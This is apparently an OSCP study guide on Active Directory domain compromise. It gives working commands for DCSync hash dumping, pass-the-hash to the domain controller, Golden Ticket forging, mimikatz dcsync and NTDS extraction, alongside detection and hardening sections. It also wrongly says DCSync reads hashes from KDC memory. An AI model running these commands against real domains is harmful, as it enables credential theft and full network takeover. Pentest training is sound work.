# Domain Compromise & Persistence

**Difficulty**: Advanced  
**Prerequisites**: [Active Directory Fundamentals](01-ad-fundamentals.md), [AD ACLs](06-ad-acls.md), [Lateral Movement](08-lateral-movement.md)  
**Estimated Study Time**: 3 hours  

### OSCP Relevance
1. **Is this tested on the OSCP exam?** Yes, the ultimate objective of the OSCP+ 40-point Active Directory set is compromising the Domain Controller.
2. **What exam phase does this apply to?** Domain dominance, post-exploitation, flag capture.
3. **Typical point value / pass impact?** 20 points for the Domain Controller proof flag.
4. **Common exam failure modes?** Failing to locate the proof flag on the DC, forgetting to capture required proof screenshots, or breaking the DC database.

---

## Learning Objectives
1. Execute full domain credential dumping via DCSync (`secretsdump.py`).
2. Understand Golden Ticket and Silver Ticket mechanics, prerequisites, and risks.
3. Establish administrative control over the Domain Controller to capture final proof flags.
4. Document the full attack chain from initial foothold to Domain Admin for exam reporting.

---

## 1. Conceptual Overview
Domain Compromise represents the zenith of an internal network penetration test: achieving total administrative control over the Active Directory domain by obtaining credentials or tickets equivalent to Domain Admin or Enterprise Admin. At this stage, the attacker can impersonate any domain identity, access all domain-joined resources, dump all password hashes stored in `NTDS.dit`, and establish long-term persistence.

```
+-------------------------------------------------------------+
|               Complete Domain Compromise Chain               |
|                                                             |
| [Initial Foothold: Web Shell on Web01]                      |
|                   |                                         |
|                   v (PrivEsc to SYSTEM -> Dump LSASS)       |
| [Extracted Domain User: svc_backup]                         |
|                   |                                         |
|                   v (BloodHound -> 'GenericAll' over Group) |
| [Added to Group: IT-Ops (Has AdminTo on File01)]            |
|                   |                                         |
|                   v (Lateral Move via evil-winrm)           |
| [File01: Found Plaintext Credentials for 'admin_john']      |
|                   |                                         |
|                   v ('admin_john' has DCSync Rights)        |
| [Execute DCSync via secretsdump.py]                         |
|                   |                                         |
|                   v (Extracted KRBTGT & Administrator Hash) |
| [Pass-the-Hash to Domain Controller (DC01)]                 |
|                   |                                         |
|                   v                                         |
| [Capture Proof Flag: C:\Users\Administrator\Desktop]        |
+-------------------------------------------------------------+
```

## 2. Technical Deep-Dive & Persistence Mechanisms
* **DCSync Attack**: Simulates a Domain Controller using the Directory Replication Service Remote Protocol (MS-DRSR). Extracts password hashes directly from the KDC memory without needing code execution on the DC.
* **Golden Ticket**:
  * A forged Ticket Granting Ticket (TGT) created using the secret NTLM hash of the `krbtgt` account.
  * Allows the attacker to impersonate any user (even non-existent users) with arbitrary group memberships (e.g., Domain Admins, Enterprise Admins).
  * Valid for 10 years by default; bypasses password changes for standard accounts.
* **Silver Ticket**:
  * A forged Service Ticket (TGS) created using the password hash of a specific service account (e.g., `cifs/dc01.corp.local`).
  * Only grants access to that specific service; does not interact with the KDC.
* **NTDS.dit Extraction**:
  * Directly extracting the Active Directory database using Volume Shadow Copy (`vssadmin create shadow /for=C:`).

## 3. Hands-on Commands & Syntax
### Dumping the Entire Domain via DCSync
```bash
# Remote DCSync from Kali against Domain Controller
impacket-secretsdump corp.local/admin_john:'Password123!'@192.168.50.70 -just-dc

# Output format:
# Administrator:500:aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c:::
# krbtgt:502:aad3b435b51404eeaad3b435b51404ee:90b5a32b6e17a3a8e9d3b4e9f78a2211:::
```

### Accessing the Domain Controller
```bash
# Pass-the-Hash directly to the DC with the extracted Administrator hash
evil-winrm -i 192.168.50.70 -u Administrator -H 8846f7eaee8fb117ad06bdd830b7586c

# Verify high-privilege context on the DC
whoami /all
hostname
ipconfig /all
```

### Forging a Golden Ticket (Impacket `ticketer.py`)
```bash
# Step 1: Identify Domain SID
# S-1-5-21-13371337-24482448-35593559

# Step 2: Forge Golden Ticket for user 'Administrator'
impacket-ticketer -domain corp.local -domain-sid S-1-5-21-13371337-24482448-35593559 -nthash 90b5a32b6e17a3a8e9d3b4e9f78a2211 Administrator

# Step 3: Load ticket into environment and authenticate
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass corp.local/Administrator@dc01.corp.local
```

## 4. Tool Walkthroughs & Options
* **Impacket `secretsdump.py`**:
  * `-just-dc`: Dumps NTLM hashes from the DC.
  * `-just-dc-ntlm`: Suppresses Kerberos keys to keep output clean.
  * `-history`: Dumps password history hashes.
* **Mimikatz (`lsadump::dcsync`)**:
  * Native Windows execution from an administrative command prompt:
    `mimikatz.exe "lsadump::dcsync /domain:corp.local /user:krbtgt" exit`

## 5. Step-by-Step Practical Workflow
1. Complete privilege escalation on intermediate pivot host.
2. Identify user with `DCSync` rights or local admin rights on the DC.
3. Execute `secretsdump.py` targeting the DC IP.
4. Locate the `Administrator` account RID 500 NTLM hash.
5. Launch `evil-winrm` targeting the DC using Pass-the-Hash.
6. Retrieve proof flag: `type C:\Users\Administrator\Desktop\proof.txt`.
7. Capture mandatory exam screenshot showing:
   * Current working shell with command prompt.
   * `whoami` output (`corp\administrator` or `nt authority\system`).
   * `ipconfig` output displaying the DC IP.
   * `type proof.txt` content.

## 6. Common Pitfalls & Defense Evasion
* *Golden Tickets in OSCP*: Golden tickets are rarely needed on the OSCP exam because once you have the KRBTGT hash, you already have the Administrator hash and can just Pass-the-Hash directly. Don't waste time forging tickets when simple PtH works!
* *Damaging the NTDS.dit*: Never attempt to stop the AD DS service on a live DC in an exam or assessment.

## 7. Detection & Mitigation
* High volume of directory replication requests (MS-DRSR) from unauthorized IPs.
* Event ID 4624: Logon Type 3 using forged tickets (PAC validation failures).

## 8. Hardening & Best Practices
* Dual password rotation for `krbtgt` account twice a year to invalidate forged tickets.
* Implement Tier 0 administrative separation: Domain Admins must never log into workstations where their credentials can be scraped from LSASS.

## 9. OSCP Exam Practical Tips & Time Management
* **Verify Current Scoring Policy**:
  > ⚠️ Needs verification: Confirm current OffSec policy regarding whether partial points are awarded for client machines if the DC is not compromised. Historically, the AD set required compromising all 3 machines to receive the full 40 points.
* Always double-check your screenshot requirements before shutting down the lab environment!

## 10. Exercises & Practice Scenarios
* In a local AD lab, run `secretsdump.py` against your DC, extract the `krbtgt` hash, and verify the hash format.

## 11. Real-World Penetration Testing Context
In an enterprise engagement, achieving Domain Admin marks the completion of technical exploitation. The tester shifts focus to impact demonstration, identifying systemic architecture flaws, and assisting the blue team with containment and eradication.

## 12. Edge Cases & Advanced Scenarios
* AdminSDHolder and SDProp manipulation for stealthy persistence.
* Skeleton Key malware injection into LSASS on the DC.
* > ⚠️ This topic requires additional research beyond raw source CS.txt.

## 13. Cheatsheet / Quick Reference Table
| Objective | Tool | Command |
| :--- | :--- | :--- |
| **DCSync Entire Domain** | Impacket | `secretsdump.py -just-dc domain/user:pass@DC_IP` |
| **Pass-the-Hash to DC** | Evil-WinRM | `evil-winrm -i DC_IP -u Administrator -H <HASH>` |
| **Dump NTDS via VSS** | Windows | `vssadmin create shadow /for=C:` |
| **Forge Golden Ticket** | Impacket | `ticketer.py -domain ... -domain-sid ... -nthash ...` |

## 14. Troubleshooting Flowchart
```
[DCSync Execution]
         |
    Access Denied?
    /            \
  [Yes]          [No]
   |               |
Check user     Hashes dumped successfully!
DCSync rights      |
               Pass-the-Hash to DC -> Capture Flag
```

---

## Sources & Further Reading
* [OffSec PEN-200 Active Directory Domain Compromise](https://www.offsec.com/)
* [Sean Metcalf: Active Directory Persistence Techniques](https://adsecurity.org/?p=1641)
* [MITRE ATT&CK: Steal or Forge Kerberos Tickets: Golden Ticket (T1558.001)](https://attack.mitre.org/techniques/T1558/001/)
